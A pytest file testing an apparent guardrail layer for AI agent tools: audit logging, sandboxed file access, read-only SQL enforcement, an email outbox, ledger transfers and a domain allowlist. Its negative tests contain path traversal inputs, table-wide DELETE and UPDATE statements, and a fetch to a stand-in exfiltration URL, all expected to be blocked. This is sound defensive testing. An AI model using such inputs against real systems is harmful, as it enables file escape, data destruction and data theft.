"""Comprehensive tests for Postgres audit store, sandbox seeding, and real tools."""
from __future__ import annotations

import json
import os
from pathlib import Path
import pytest

from guardrail.config import Settings
from guardrail.core.engine import GuardrailEngine
from guardrail.core.models import AgentAction, Decision, Verdict
from guardrail.policy.models import load_policy
from guardrail.storage.audit import PostgresAuditStore, build_audit_store
from guardrail.llm.mock import MockProvider

try:
    from tools import fs_tool, db_tool, email_tool, http_tool, ledger_tool
except ImportError:
    from guardrail.tools import fs_tool, db_tool, email_tool, http_tool, ledger_tool

DB_URL = os.environ.get(
    "GUARDRAIL_DATABASE_URL",
    os.environ.get("DATABASE_URL", "postgresql://postgres@localhost:5432/guardrail")
)


def test_postgres_audit_store():
    """Verify PostgresAuditStore records to guardrail.audit and queries recent verdicts."""
    store = PostgresAuditStore(DB_URL)
    req_id = f"test_req_{os.urandom(4).hex()}"
    v = Verdict(
        decision=Decision.APPROVE,
        request_id=req_id,
        policy_version="2026-10-03.1",
        latency_ms=15.4,
        explanation="Approved test action",
        dimensions={"safe": True, "authorized": True},
        results=[],
    )
    payload = {"agent_id": "agent-pg", "role": "admin", "tool": "run_sql", "params": {"query": "SELECT 1"}}
    store.record(payload, v)

    recent = store.recent(limit=10)
    assert len(recent) > 0
    found = next((r for r in recent if r["request_id"] == req_id), None)
    assert found is not None
    assert found["decision"] == "APPROVE"
    assert found["agent_id"] == "agent-pg"
    assert found["tool"] == "run_sql"
    assert found["payload_json"]["role"] == "admin"
    store.close()


def test_fs_tool_real_file_write_and_sandbox_confinement():
    """Verify fs_tool writes and reads files inside workspace and blocks path traversal."""
    test_fname = f"unit_test_{os.urandom(4).hex()}.txt"
    content = "Guardrail test content: sandbox file isolation."

    # Write file
    res = fs_tool.write_file(test_fname, content)
    assert res["status"] == "success"

    # Read file
    read_back = fs_tool.read_file(test_fname)
    assert read_back == content

    # List dir
    entries = fs_tool.list_dir(".")
    assert test_fname in entries

    # Path traversal block
    with pytest.raises(PermissionError):
        fs_tool.read_file("../../outside_workspace.txt")

    with pytest.raises(PermissionError):
        fs_tool.write_file("../../escaped.txt", "hacked")


def test_db_tool_real_queries_and_read_only_enforcement():
    """Verify db_tool allows safe SELECTs, blocks modifications in read_only, and executes delete."""
    # 1. Read-only SELECT succeeds
    rows = db_tool.run_sql("SELECT customer_id, name, balance FROM business.customers ORDER BY customer_id LIMIT 3;", read_only=True)
    assert len(rows) >= 3
    assert "customer_id" in rows[0]

    # 2. Modify attempt under read_only raises PermissionError
    with pytest.raises(PermissionError):
        db_tool.run_sql("DELETE FROM business.customers WHERE customer_id = 'cust_001';", read_only=True)

    with pytest.raises(PermissionError):
        db_tool.run_sql("UPDATE business.customers SET balance = 0;", read_only=True)

    # 3. Export table produces valid JSON
    exported = db_tool.export_table("business.customers", format="json")
    data = json.loads(exported)
    assert isinstance(data, list)
    assert len(data) >= 3

    # 4. Delete records with targeted condition changes real row
    # Insert a temporary customer to delete
    tmp_id = f"cust_tmp_{os.urandom(3).hex()}"
    db_tool.run_sql(
        f"INSERT INTO business.customers (customer_id, name, email, tier, balance) "
        f"VALUES ('{tmp_id}', 'Temp Customer', '{tmp_id}@test.com', 'standard', 100.00);",
        read_only=False
    )
    del_res = db_tool.delete_records("business.customers", f"customer_id = '{tmp_id}'")
    assert del_res["status"] == "success"
    assert del_res["deleted_count"] == 1


def test_email_tool_saves_eml_to_outbox():
    """Verify email_tool writes .eml file into sandbox/outbox/ with proper headers."""
    to_addr = f"analyst_{os.urandom(3).hex()}@example.com"
    subject = "Monthly Security Assessment"
    body = "Security audit completed. No anomalies detected."

    res = email_tool.send_email(to=to_addr, subject=subject, body=body)
    assert res["to"] == to_addr
    assert res["eml_path"] is not None

    eml_file = Path(res["eml_path"])
    assert eml_file.exists()
    content = eml_file.read_text(encoding="utf-8")
    assert f"To: {to_addr}" in content
    assert f"Subject: {subject}" in content
    assert body in content


def test_http_tool_allowlist_enforcement():
    """Verify http_tool enforces allowed domains and blocks unlisted ones."""
    # Disallowed domain raises PermissionError
    with pytest.raises(PermissionError) as exc_info:
        http_tool.fetch_url("https://malicious-exfiltration-site.com/steal?data=123")
    assert "blocked: domain 'malicious-exfiltration-site.com' is not in allowed domains" in str(exc_info.value)


def test_ledger_tool_transactional_transfer_and_refund():
    """Verify ledger_tool performs transactional balance transfers and refunds."""
    # Setup two test accounts in ledger
    acct_a = "acct_reserve_alpha"
    acct_b = "acct_ops_beta"

    # Transfer funds
    tx_res = ledger_tool.transfer_funds(
        from_account=acct_a,
        to_account=acct_b,
        amount=250.00,
        description="Tranche allocation"
    )
    assert tx_res["status"] == "success"
    tx_id = tx_res["transaction_id"]
    assert tx_id.startswith("tx_")

    # Verify balance delta
    bal_b = ledger_tool.get_balance(acct_b)
    assert bal_b >= 250.00

    # Execute refund
    ref_res = ledger_tool.refund(tx_id, reason="Allocation adjustment")
    assert ref_res["status"] == "refunded"
    assert ref_res["original_transaction_id"] == tx_id
    assert ref_res["amount"] == 250.00


def test_engine_integration_with_postgres_audit():
    """Verify GuardrailEngine validates actions and records directly to PostgresAuditStore."""
    policy = load_policy("config/policy.yaml")
    settings = Settings.from_env()
    store = build_audit_store(settings)
    engine = GuardrailEngine(policy=policy, llm=MockProvider(), audit=store)

    action = AgentAction(
        agent_id="test-agent",
        role="analyst",
        tool="get_balance",
        params={"account_id": "cust_001"},
        user_goal="Check Acme account balance",
    )
    verdict = engine.validate(action)
    assert verdict.decision == Decision.APPROVE

    # Verify verdict landed in Postgres
    recent = store.recent(limit=5)
    match = next((r for r in recent if r["request_id"] == verdict.request_id), None)
    assert match is not None
    assert match["decision"] == "APPROVE"
    assert match["tool"] == "get_balance"
    store.close()
